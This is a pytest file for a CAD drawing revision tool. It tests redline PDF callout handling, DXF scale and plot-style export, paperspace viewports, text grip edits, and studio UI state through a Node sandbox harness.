    raster_dxf = _make_framed_plate_dxf(tmp_path / "raster.dxf", hole_r=6.0)
    raster_pdf = tmp_path / "raster.pdf"
    rw = PdfWriter()
    rp = rw.add_blank_page(width=420.0 * MM_TO_PT, height=297.0 * MM_TO_PT)
    img_xobj = DecodedStreamObject()
    img_xobj.set_data(b"\xff\xff\xff")
    img_xobj[NameObject("/Type")] = NameObject("/XObject")
    img_xobj[NameObject("/Subtype")] = NameObject("/Image")
    img_xobj[NameObject("/Width")] = NumberObject(1)
    img_xobj[NameObject("/Height")] = NumberObject(1)
    img_xobj[NameObject("/ColorSpace")] = NameObject("/DeviceRGB")
    img_xobj[NameObject("/BitsPerComponent")] = NumberObject(8)
    rp[NameObject("/Resources")] = DictionaryObject(
        {NameObject("/XObject"): DictionaryObject({NameObject("/Im0"): rw._add_object(img_xobj)})}
    )
    rc_stream = DecodedStreamObject()
    rc_stream.set_data(b"q 400 0 0 280 20 10 cm /Im0 Do Q\n")
    rp[NameObject("/Contents")] = rw._add_object(rc_stream)
    rp[NameObject("/Annots")] = ArrayObject(
        [
            rw._add_object(
                DictionaryObject(
                    {
                        NameObject("/Type"): NameObject("/Annot"),
                        NameObject("/Subtype"): NameObject("/FreeText"),
                        NameObject("/Rect"): RectangleObject([cx_pt - 20.0, cy_pt - 15.0, cx_pt + 20.0, cy_pt + 15.0]),
                        NameObject("/Contents"): TextStringObject("此处通孔改为 Ø18"),
                    }
                )
            )
        ]
    )
    with raster_pdf.open("wb") as fh:
        rw.write(fh)
    raster_res = run_redline_pdf_to_closeout(
        raster_dxf, raster_pdf, tmp_path / "raster_out", auto_execute=True
    )
    assert raster_res["page_associations"][0]["registration_confidence"] == "uncalibrated_page_fallback"
    assert raster_res["execution_records"][0]["executed"] is False

    multi_dxf = _make_framed_plate_dxf(tmp_path / "multisheet.dxf", hole_r=6.0)
    mdoc = ezdxf.readfile(multi_dxf)
    mdoc.modelspace().add_lwpolyline(
        [(500.0, 0.0), (920.0, 0.0), (920.0, 297.0), (500.0, 297.0)],
        close=True,
        dxfattribs={"layer": "FRAME"},
    )
    mdoc.saveas(multi_dxf)
    drawn_multisheet_pdf = _make_redline_callout_pdf(
        tmp_path / "multisheet_overlay.pdf", text="此处通孔改为 Ø18", draw_frame=True
    )
    multi_res = run_redline_pdf_to_closeout(
        multi_dxf, drawn_multisheet_pdf, tmp_path / "multi_out", auto_execute=True
    )
    assert multi_res["page_associations"][0]["registration_confidence"] == "ambiguous_multisheet_dxf_frames"
    assert multi_res["execution_records"][0]["executed"] is False

    # 4) Negation, uncertainty, and '或' choice callouts must NOT mutate geometry
    for idx, non_det_txt in enumerate(
        (
            "不要将此处通孔改为 Ø18",
            "禁止扩孔 4mm",
            "Do not change this hole to Ø18",
            "是否将此处通孔改为 Ø18",
            "此处通孔改为 Ø18（待确认）",
            "此处通孔改为 Ø18 或 Ø20",
        )
    ):
        nd_dxf = _make_framed_plate_dxf(tmp_path / f"nd_{idx}.dxf", hole_r=6.0)
        nd_pdf = _make_redline_callout_pdf(tmp_path / f"nd_{idx}.pdf", text=non_det_txt)
        nd_res = run_redline_pdf_to_closeout(
            nd_dxf, nd_pdf, tmp_path / f"nd_out_{idx}", auto_execute=True
        )
        assert nd_res["execution_records"][0]["executed"] is False

    # 5) $DIMLFAC negative PaperSpace-only scale (=1.0 in ModelSpace) & positive move scaling
    neg_lfac_dxf = _make_framed_plate_dxf(tmp_path / "neg_dimlfac.dxf", hole_r=6.0)
    ndoc = ezdxf.readfile(neg_lfac_dxf)
    ndoc.header["$DIMLFAC"] = -2.0
    ndoc.saveas(neg_lfac_dxf)
    assert resolve_document_dimlfac(ndoc) == pytest.approx(1.0)
    assert _normalize_dimlfac_for_space(-2.0, is_paperspace=True) == pytest.approx(2.0)

    pos_lfac_dxf = _make_framed_plate_dxf(tmp_path / "pos_dimlfac.dxf", hole_center=(150.0, 120.0), hole_r=6.0)
    pdoc = ezdxf.readfile(pos_lfac_dxf)
    pdoc.header["$DIMLFAC"] = 2.0
    pdoc.saveas(pos_lfac_dxf)
    mv_out_dir = tmp_path / "pos_dimlfac_moved_dir"
    mv_res = execute_nl_region_revision(
        pos_lfac_dxf,
        mv_out_dir,
        "将圆孔右移 20mm",
        region_box=(135.0, 105.0, 165.0, 135.0),
    )
    assert mv_res["status"] in {"passed", "revised", "applied"}
    moved_circle = next(e for e in ezdxf.readfile(mv_res["output_path"]).modelspace() if e.dxftype() == "CIRCLE")
    assert moved_circle.dxf.center.x == pytest.approx(160.0)

    # 6) UX-Opt-3: Per-item fault isolation — crashing item #1 must NOT abort valid item #2
    iso_dxf = _make_framed_plate_dxf(tmp_path / "iso.dxf", hole_center=(100.0, 120.0), hole_r=6.0)
    idoc = ezdxf.readfile(iso_dxf)
    idoc.modelspace().add_circle((220.0, 120.0), 6.0, dxfattribs={"layer": "OUTLINE"})
    idoc.saveas(iso_dxf)
    iso_pdf = tmp_path / "iso.pdf"
    iw = PdfWriter()
    ip = iw.add_blank_page(width=420.0 * MM_TO_PT, height=297.0 * MM_TO_PT)
    isf = DecodedStreamObject()
    isf.set_data(f"0 0 0 RG 1 w 0 0 {420.0 * MM_TO_PT:.2f} {297.0 * MM_TO_PT:.2f} re S\n".encode("ascii"))
    ip[NameObject("/Contents")] = iw._add_object(isf)
    a1 = DictionaryObject(
        {
            NameObject("/Type"): NameObject("/Annot"),
            NameObject("/Subtype"): NameObject("/FreeText"),
            NameObject("/Rect"): RectangleObject([100.0 * MM_TO_PT - 20, 120.0 * MM_TO_PT - 15, 100.0 * MM_TO_PT + 20, 120.0 * MM_TO_PT + 15]),
            NameObject("/Contents"): TextStringObject("此处通孔改为 Ø16"),
        }
    )
    a2 = DictionaryObject(
        {
            NameObject("/Type"): NameObject("/Annot"),
            NameObject("/Subtype"): NameObject("/FreeText"),
            NameObject("/Rect"): RectangleObject([220.0 * MM_TO_PT - 20, 120.0 * MM_TO_PT - 15, 220.0 * MM_TO_PT + 20, 120.0 * MM_TO_PT + 15]),
            NameObject("/Contents"): TextStringObject("此处通孔改为 Ø20"),
        }
    )
    ip[NameObject("/Annots")] = ArrayObject([iw._add_object(a1), iw._add_object(a2)])
    with iso_pdf.open("wb") as fh:
        iw.write(fh)

    import cad_skill_core.revision.redline_pdf as rl_mod

    orig_nl = rl_mod.execute_nl_region_revision

    def _flaky_nl(src_p: Any, out_d: Any, prompt: str, **kwargs: Any) -> dict[str, Any]:
        if "Ø16" in prompt:
            raise RuntimeError("injected single-item failure")
        return orig_nl(src_p, out_d, prompt, **kwargs)

    monkeypatch.setattr(rl_mod, "execute_nl_region_revision", _flaky_nl)
    iso_res = run_redline_pdf_to_closeout(
        iso_dxf, iso_pdf, tmp_path / "iso_out", auto_execute=True
    )
    statuses = [rec["status"] for rec in iso_res["execution_records"]]
    assert statuses == ["pending_manual_review", "checks_passed"]
    assert iso_res["execution_records"][0]["executed"] is False
    assert iso_res["execution_records"][1]["executed"] is True
    revised_radii = sorted(
        round(float(e.dxf.radius), 3)
        for e in ezdxf.readfile(iso_res["revised_dxf"]).modelspace()
        if e.dxftype() == "CIRCLE"
    )
    assert revised_radii == [6.0, 10.0]


def test_r8_p1_29_to_33_vector_scene_ctb_pdf_paperspace_and_grip_edit(tmp_path: Path) -> None:
    # 1) INSERT ATTRIB extraction in both vector_scene & vector_pdf_delivery
    attrib_dxf = tmp_path / "attrib_titleblock.dxf"
    doc = ezdxf.new("R2010")
    doc.units = ezdxf.units.MM
    tb = doc.blocks.new("TB_BLK")
    tb.add_lwpolyline([(0, 0), (120, 0), (120, 40), (0, 40)], close=True)
    tb.add_attdef("DWG_NO", (10, 15), dxfattribs={"height": 4.0})
    br = doc.modelspace().add_blockref("TB_BLK", (0, 0))
    br.add_auto_attribs({"DWG_NO": "GB-2026-777"})
    doc.saveas(attrib_dxf)

    sc_attr = extract_dxf_vector_scene(attrib_dxf)
    assert any(p.get("k") == "text" and "GB-2026-777" in str(p.get("t", "")) for p in sc_attr["primitives"])
    pdf_attr = tmp_path / "attrib_titleblock.pdf"
    export_dxf_vector_pdf_with_ctb(attrib_dxf, pdf_attr)
    assert "GB-2026-777" in PdfReader(str(pdf_attr)).pages[0].extract_text()

    # 2) INSERT BYLAYER vs BYBLOCK vs TrueColor/DASHED + monochrome.ctb explicit layer lineweight
    inh_dxf = tmp_path / "inh.dxf"
    idoc = ezdxf.new("R2010")
    idoc.units = ezdxf.units.MM
    if "DASHED" not in idoc.linetypes:
        idoc.linetypes.add("DASHED", pattern=[0.6, 0.4, -0.2])
    idoc.layers.add("WALLS", color=3, lineweight=35)
    idoc.layers.add("INS_HOST", color=2, lineweight=18)
    blk = idoc.blocks.new("MIX_BLK")
    blk.add_line((0, 0), (100, 0), dxfattribs={"layer": "WALLS", "color": 256, "lineweight": -1})
    blk.add_line((0, 20), (100, 20), dxfattribs={"layer": "0", "color": 0, "lineweight": -2})
    tc_ln = blk.add_line((0, 40), (100, 40), dxfattribs={"layer": "WALLS", "linetype": "DASHED"})
    tc_ln.rgb = (0, 128, 255)
    idoc.modelspace().add_blockref("MIX_BLK", (0, 0), dxfattribs={"layer": "INS_HOST", "color": 1, "lineweight": 70})
    idoc.saveas(inh_dxf)

    ctb_json = tmp_path / "color.ctb"
    ctb_json.write_text(
        json.dumps({"1": {"color": "#FF0000"}, "3": {"color": "#00AA00"}}),
        encoding="utf-8",
    )
    inh_pdf = tmp_path / "inh.pdf"
    export_dxf_vector_pdf_with_ctb(inh_dxf, inh_pdf, ctb_source=ctb_json)
    raw_inh = PdfReader(str(inh_pdf)).pages[0].get_contents().get_data().decode("latin-1", errors="replace")
    rg_list = re.findall(r"([0-9.]+ [0-9.]+ [0-9.]+) RG", raw_inh)
    assert any(float(m.split()[1]) > 0.4 and float(m.split()[0]) < 0.2 for m in rg_list)
    assert any(float(m.split()[2]) > 0.8 and float(m.split()[1]) > 0.4 for m in rg_list)
    assert re.findall(r"(\[[^\]]+\] [0-9.]+) d", raw_inh)

    mono_dxf = tmp_path / "mono_lw.dxf"
    mdoc = ezdxf.new("R2010")
    mdoc.units = ezdxf.units.MM
    mdoc.layers.add("HEAVY", color=7, lineweight=90)
    mdoc.modelspace().add_line((0, 0), (100, 0), dxfattribs={"layer": "heavy", "color": 1, "lineweight": -1})
    mdoc.saveas(mono_dxf)
    mono_pdf = tmp_path / "mono_lw.pdf"
    export_dxf_vector_pdf_with_ctb(mono_dxf, mono_pdf, ctb_source="monochrome.ctb")
    raw_mono = PdfReader(str(mono_pdf)).pages[0].get_contents().get_data().decode("latin-1", errors="replace")
    widths_pt = [float(x) for x in re.findall(r"([0-9.]+) w", raw_mono)]
    assert any(abs(w - 0.90 * MM_TO_PT) < 0.2 for w in widths_pt)

    # 3) PaperSpace VSF_OFF (0x20000) skipped & MS truncation propagated to active PaperSpace viewport
    ps_dxf = tmp_path / "ps.dxf"
    pdoc = ezdxf.new("R2018")
    for idx in range(130):
        x = -500.0 + idx * 2.0 if idx < 125 else 36.0 + (idx - 125) * 2.0
        pdoc.modelspace().add_line((x, 0.0), (x, 50.0))
    psp = pdoc.layout("Layout1")
    vp_off = psp.add_viewport(center=(50, 50), size=(40, 30), view_center_point=(40, 25), view_height=60)
    vp_off.dxf.status = 2
    vp_off.dxf.flags = int(vp_off.dxf.get("flags", 0) or 0) | 0x20000
    assert extract_paperspace_viewports(pdoc, "Layout1") == []

    vp_on = psp.add_viewport(center=(100, 100), size=(80, 60), view_center_point=(40, 25), view_height=60)
    vp_on.dxf.status = 2
    pdoc.saveas(ps_dxf)
    ps_scene = extract_dxf_vector_scene(ps_dxf, layout_name="Layout1", primitive_limit=15)
    assert ps_scene["preview_truncated"] is True

    # 4) ALIGNED (halign=3) & FIT (halign=5) TEXT grip_edit preserves horizontal midpoint
    for label, halign_code in (("aligned", 3), ("fit", 5)):
        g_dxf = tmp_path / f"grip_{label}.dxf"
        gdoc = ezdxf.new("R2010")
        txt = gdoc.modelspace().add_text(
            "SPAN_NOTE",
            dxfattribs={
                "insert": (0.0, 0.0),
                "align_point": (100.0, 0.0),
                "height": 5.0,
                "halign": halign_code,
            },
        )
        t_handle = txt.dxf.handle
        gdoc.saveas(g_dxf)
        g_out = tmp_path / f"grip_{label}_out.dxf"
        res_g = apply_annotation_grip_drag(
            g_dxf, g_out, handle=t_handle, target_xy=(50.0, 12.0)
        )
        assert res_g.get("status") in {"ok", "revised", "applied"} or Path(g_out).is_file()
        updated = ezdxf.readfile(g_out).entitydb[t_handle]
        assert (updated.dxf.insert.x, updated.dxf.insert.y) == pytest.approx((0.0, 12.0))
        assert (updated.dxf.align_point.x, updated.dxf.align_point.y) == pytest.approx((100.0, 12.0))


def test_r8_studio_js_and_mcp_app_ui_hardening(tmp_path: Path) -> None:
    node_bin = _find_node()
    harness = tmp_path / "verify_wave7b_studio.mjs"
    harness.write_text(
        f"""
import assert from "node:assert/strict";
import fs from "node:fs";
import path from "node:path";
import vm from "node:vm";

const STUDIO_DIR = {json.dumps(str(STUDIO_DIR))};
const MCP_UI_PY = {json.dumps(str(MCP_APP_UI_PATH))};
const readStudio = (f) => fs.readFileSync(path.join(STUDIO_DIR, f), "utf8");

function makeEl(id = "") {{
  const classSet = new Set();
  const children = [];
  return {{
    id, tagName: "DIV", style: {{ display: "" }}, dataset: {{}}, value: "", textContent: "",
    _html: "", get innerHTML() {{ return this._html; }}, set innerHTML(v) {{ this._html = String(v); children.length = 0; }},
    width: 1200, height: 800, clientWidth: 1200, clientHeight: 800,
    parentElement: {{ getBoundingClientRect: () => ({{ width: 1200, height: 800, left: 0, top: 0 }}) }},
    getBoundingClientRect: () => ({{ width: 1200, height: 800, left: 0, top: 0 }}),
    classList: {{
      add: c => classSet.add(c), remove: c => classSet.delete(c),
      toggle: (c, f) => f === undefined ? (classSet.has(c) ? classSet.delete(c) : classSet.add(c)) : (f ? classSet.add(c) : classSet.delete(c)),
      contains: c => classSet.has(c),
    }},
    setAttribute: () => {{}}, getAttribute: () => null,
    appendChild: ch => {{ children.push(ch); return ch; }}, children,
    querySelector: () => null, querySelectorAll: () => [], addEventListener: () => {{}},
    getContext: () => ({{
      save(){{}}, restore(){{}}, clearRect(){{}}, fillRect(){{}}, strokeRect(){{}}, beginPath(){{}},
      moveTo(){{}}, lineTo(){{}}, arc(){{}}, stroke(){{}}, fill(){{}}, closePath(){{}}, setLineDash(){{}},
      translate(){{}}, rotate(){{}}, scale(){{}}, fillText(){{}}, measureText: () => ({{ width: 40 }}),
    }}),
  }};
}}

function makeSandbox(fetchFn) {{
  const els = new Map();
  const getEl = (id) => {{ if (!els.has(id)) els.set(id, makeEl(id)); return els.get(id); }};
  const ctx = {{
    window: {{ devicePixelRatio: 1, addEventListener: () => {{}}, localStorage: {{ getItem: () => null, setItem: () => {{}} }}, location: {{ origin: "http://127.0.0.1:8765", pathname: "/studio" }} }},
    document: {{ getElementById: getEl, createElement: () => makeEl(), querySelector: () => null, querySelectorAll: () => [], addEventListener: () => {{}}, body: makeEl("body") }},
    console, setTimeout, clearTimeout, requestAnimationFrame: cb => {{ cb(); return 1; }}, cancelAnimationFrame: () => {{}},
    Map, Set, WeakMap, WeakSet, Array, Object, Number, String, Boolean, Math, JSON, Date, RegExp, Error, Promise,
    fetch: fetchFn || (async () => ({{ ok: true, status: 200, json: async () => ({{}}), text: async () => "{{}}" }})),
    activeTab: "revise", darkCadTheme: true, plotPreviewMode2D: false,
    camPanX: 0, camPanY: 0, camScale: 1.0, cadScene: null,
    revState: {{ dxfPath: null, sha256: null, taskId: null, artifactName: null, units: "mm", entities: [], selectedEntity: null }},
    lastTaskData: null, hiddenLayers: new Set(), highlightedHandle: null, highlightedHandleSet: null,
    marqueeMode2D: false, spaceHeld2D: false, isPanning2D: false,
    savedRegionPins2D: [], editingPinIndex2D: null, hoverHandle2D: null,
    versionStack2D: [], versionCursor2D: -1, currentVectorDiff2D: null, vectorDiffActive2D: false,
    legacyAuditIssues2D: [], redlineCloseoutItems2D: [], redlineCloseoutMetaTotal2D: 0,
    activeRedlineCardId2D: null, activeRedlineBox2D: null, activeLayoutName2D: "Model",
    lastLayoutSceneRef2D: null, savedLayerIsolationSnapshot2D: null, layerFilterText2D: "",
    activeDryRunPreview2D: null, activeGripDrag2D: null, gripEditMode2D: true,
    draw2DScene: () => {{}}, draw3D: () => {{}}, resizeCanvases: () => {{}},
    procOverlayActive: () => false, procStep: -1, procHandleStage: new Map(),
    setAlert: () => {{}}, authHeaders: () => ({{}}), renderReviseSidebar: () => {{}},
    renderArtifactBar2D: () => {{}}, syncAcceptanceToActiveVersion2D: () => {{}},
    syncActiveVersionExports2D: () => {{}}, closePromptPill2D: () => {{}},
    syncVersionButtons2D: () => {{}}, syncLayerIsolationBannerDOM2D: () => {{}},
    syncLayerIsolationButtons2D: () => {{}}, renderLayerPanel: () => {{}},
    installDimensionDrag: () => {{}},
    measure2D: {{ mode: null, complete: false, start: () => {{}}, readout: () => "", paint: () => {{}}, cardInfo: () => null }},
  }};
  ctx.globalThis = ctx;
  ctx.self = ctx;
  vm.createContext(ctx);
  vm.runInContext(readStudio("core-utils.js"), ctx);
  vm.runInContext(readStudio("cad_tools.js"), ctx);
  vm.runInContext(readStudio("canvas-renderer.js"), ctx);
  return ctx;
}}

// 1) JS1 & JS2: Meters LWT distinct lineweights, 100m civil fit, and OFF/FROZEN layer suppression
const selSrc = readStudio("canvas-selection-and-scope.js");
const ctx1 = makeSandbox();
vm.runInContext(selSrc.slice(selSrc.indexOf("const _PLOT_ACI_LIGHT_PALETTE_2D"), selSrc.indexOf("function syncLayoutSelector2D")), ctx1);

ctx1.cadScene = {{ insunits: 6, units: 6, active_layout: "Model", bounds_mm: [0, 0, 10, 6], layers: [], primitives: [] }};
ctx1.fit2DCamera();
const pxPerMmZoom = ctx1.sceneScalePxPerMm2D(ctx1.clampCamScale2D(5000.0), ctx1.cadScene);
const lw013 = ctx1.resolvePrimitivePlotAppearance({{ k: "seg", l: "W", lw: 0.13 }}, {{ name: "W", aci_color: 7, plot: true, plottable: true }}, pxPerMmZoom, {{ plotOn: true, scaleIsPxPerMm: true }}).lw;
const lw211 = ctx1.resolvePrimitivePlotAppearance({{ k: "seg", l: "W", lw: 2.11 }}, {{ name: "W", aci_color: 7, plot: true, plottable: true }}, pxPerMmZoom, {{ plotOn: true, scaleIsPxPerMm: true }}).lw;
assert(lw211 > lw013 * 4, `Expected distinct meter LWT widths, got ${{lw013}} vs ${{lw211}}`);

ctx1.cadScene = {{ insunits: 4, active_layout: "Model", bounds_mm: [0, 0, 100000, 60000] }};
ctx1.fit2DCamera();
assert(100000 * ctx1.camScale <= 1136.5, `Civil drawing overflowed canvas: ${{100000 * ctx1.camScale}}`);

const offScene = {{
  insunits: 4, active_layout: "Model",
  layers: [
    {{ name: "OFF_L", is_off: true, is_frozen: false, plot: true, plottable: true }},
    {{ name: "FRZ_L", is_off: false, is_frozen: true, plot: true, plottable: true }},
  ],
  entities_meta: {{ "10": {{ t: "TEXT", l: "OFF_L", ro: false }}, "11": {{ t: "TEXT", l: "FRZ_L", ro: false }} }},
  primitives: [{{ k: "text", h: "10", l: "OFF_L", x: 0, y: 0, s: 5, t: "A" }}, {{ k: "text", h: "11", l: "FRZ_L", x: 0, y: 10, s: 5, t: "B" }}],
}};
assert.equal(ctx1.resolvePrimitivePlotAppearance(offScene.primitives[0], offScene.layers[0], 1.0, {{ plotOn: false }}).visible, false);
assert.equal(ctx1.resolvePrimitivePlotAppearance(offScene.primitives[1], offScene.layers[1], 1.0, {{ plotOn: false }}).visible, false);
assert.equal(ctx1.StudioCadTools2D.collectAnnotationGrips2D(offScene, new Set()).length, 0);

// 2) JS3: Version switch clears activeGripDrag2D, hoverHandle2D, savedRegionPins2D & blocks stale grip commit
const gripPosts = [];
const ctx3 = makeSandbox(async (url, opts) => {{
  gripPosts.push({{ url, body: opts?.body ? JSON.parse(opts.body) : null }});
  return {{ ok: true, status: 200, json: async () => ({{ status: "ok" }}), text: async () => '{{"status":"ok"}}' }};
}});
ctx3.resetRedlineCloseoutState2D = () => {{ ctx3.redlineCloseoutItems2D = []; }};
vm.runInContext(selSrc.slice(selSrc.indexOf("function cloneRedlineSnapshot2D"), selSrc.indexOf("function findClickedPinIndex2D")), ctx3);
const evSrc = readStudio("canvas-events.js");
vm.runInContext(evSrc.slice(evSrc.indexOf("let gripSaving2D = false;"), evSrc.indexOf("// ---- PaperSpace / ModelSpace Layout Switcher")), ctx3);

const sV0 = {{ dxf_path: "/ws/v0.dxf", sha256: "s0", primitives: [] }};
const sV1 = {{ dxf_path: "/ws/v1.dxf", sha256: "s1", primitives: [] }};
ctx3.initVersionStack2D("/ws/v0.dxf", sV0, "s0", "v0", [], "t0");
ctx3.pushVersionNode2D("/ws/v1.dxf", sV1, null, "edit1", {{ taskId: "t1", feedbackId: "fb1" }});
ctx3.cadScene = sV1;
const staleDrag = {{ handle: "H1", kind: "TEXT", curWx: 20, curWy: 30, scene: sV1 }};
ctx3.activeGripDrag2D = staleDrag;
ctx3.hoverHandle2D = "H9";
ctx3.savedRegionPins2D.push({{ idx: 1, wx0: 0, wy0: 0, wx1: 5, wy1: 5, text: "pin1", handles: ["H1"] }});
ctx3.applyVersionNode2D(0);
assert.equal(ctx3.activeGripDrag2D, null);
assert.equal(ctx3.hoverHandle2D, null);
assert.equal(ctx3.savedRegionPins2D.length, 0);
await ctx3.commitGripDrag2D(staleDrag);
assert.equal(gripPosts.some(c => c.url === "/api/v1/tasks/grip-edit"), false);

// 3) JS4: Redline upload async race does not clobber Drawing B
let resolveRedline = null;
const ctx4 = makeSandbox(async (url) => {{
  if (url === "/api/v1/tasks/redline-closeout") return await new Promise(r => {{ resolveRedline = r; }});
  return {{ ok: true, status: 200, json: async () => ({{}}), text: async () => "{{}}" }};
}});
const revSrc = readStudio("revise-and-upload.js");
ctx4.normalizeRedlineCloseoutItems2D = d => d.execution_records || [];
ctx4.renderRedlineCloseoutCardsStudio = () => {{}};
ctx4.selectRevisedDrawing2D = (d) => {{ ctx4.cadScene = d.scene; }};
vm.runInContext(revSrc.slice(revSrc.indexOf("async function runRedlineCloseoutFromUploadedPdf("), revSrc.indexOf("function applyPavPreset(")), ctx4);

ctx4.cadScene = {{ dxf_path: "/ws/A.dxf", sha256: "a" }};
ctx4.revState.dxfPath = "/ws/A.dxf";
const pInflight = ctx4.runRedlineCloseoutFromUploadedPdf("/ws/rl.pdf", "rl.pdf");
await new Promise(r => setTimeout(r, 5));
ctx4.cadScene = {{ dxf_path: "/ws/B.dxf", sha256: "b" }};
ctx4.revState.dxfPath = "/ws/B.dxf";
resolveRedline({{ ok: true, status: 200, text: async () => JSON.stringify({{ revised_dxf: "/ws/A_rev.dxf", scene: {{ dxf_path: "/ws/A_rev.dxf" }}, inventory: {{}}, execution_records: [{{ id: "RL-01" }}] }}) }});
await pInflight;
assert.equal(ctx4.cadScene.dxf_path, "/ws/B.dxf");
assert.equal(ctx4.redlineCloseoutItems2D.length, 0);

// 4) JS5: mcp_app_ui.py isTrustedHostMessage & candidate_handles: null when empty
const uiPy = fs.readFileSync(MCP_UI_PY, "utf8");
assert.equal(/candidate_handles:\\s*handlesSnap\\b/.test(uiPy), false);
const parentWin = {{}};
const uiCtx = vm.createContext({{ window: {{ parent: parentWin }} }});
vm.runInContext(uiPy.slice(uiPy.indexOf("let trustedHostOrigin = null;"), uiPy.indexOf("function sendRpcNotification(")), uiCtx);
assert.equal(uiCtx.isTrustedHostMessage({{ source: undefined, origin: "https://evil.example" }}), false);
assert.equal(uiCtx.isTrustedHostMessage({{ source: parentWin, origin: "https://host.example" }}), true);
assert.equal(uiCtx.isTrustedHostMessage({{ source: parentWin, origin: "" }}), false);
console.log("STUDIO_AND_MCP_UI_OK");
""",
        encoding="utf-8",
    )
    proc = subprocess.run([node_bin, str(harness)], capture_output=True, text=True, check=False)
    assert proc.returncode == 0, f"STDOUT:\n{proc.stdout}\nSTDERR:\n{proc.stderr}"
    assert "STUDIO_AND_MCP_UI_OK" in proc.stdout
